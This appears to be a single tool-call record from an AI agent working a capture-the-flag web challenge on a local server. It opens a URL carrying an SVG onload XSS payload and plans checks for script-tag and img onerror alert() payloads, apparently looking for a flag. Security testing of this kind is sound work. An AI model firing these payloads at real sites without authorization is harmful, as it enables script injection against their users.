# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, open XSS payload URL and check for alert dialog or flag in DOM","directly_call_identifier":"verify_svg_xss_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":20,"url":"http://127.0.0.1:32806/page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E"},"next_movements":[{"content":"验证 \u003cscript\u003ealert('XSS')\u003c/script\u003e Payload 执行结果","id":"verify_script_xss_payload","op":"add"},{"content":"验证 \u003cimg src=x onerror=alert('XSS')\u003e Payload 执行结果","id":"verify_img_xss_payload","op":"add"},{"content":"验证 \u003csvg/onload=alert('XSS')\u003e Payload 执行结果","id":"verify_svg_xss_payload","op":"doing"}]}
```

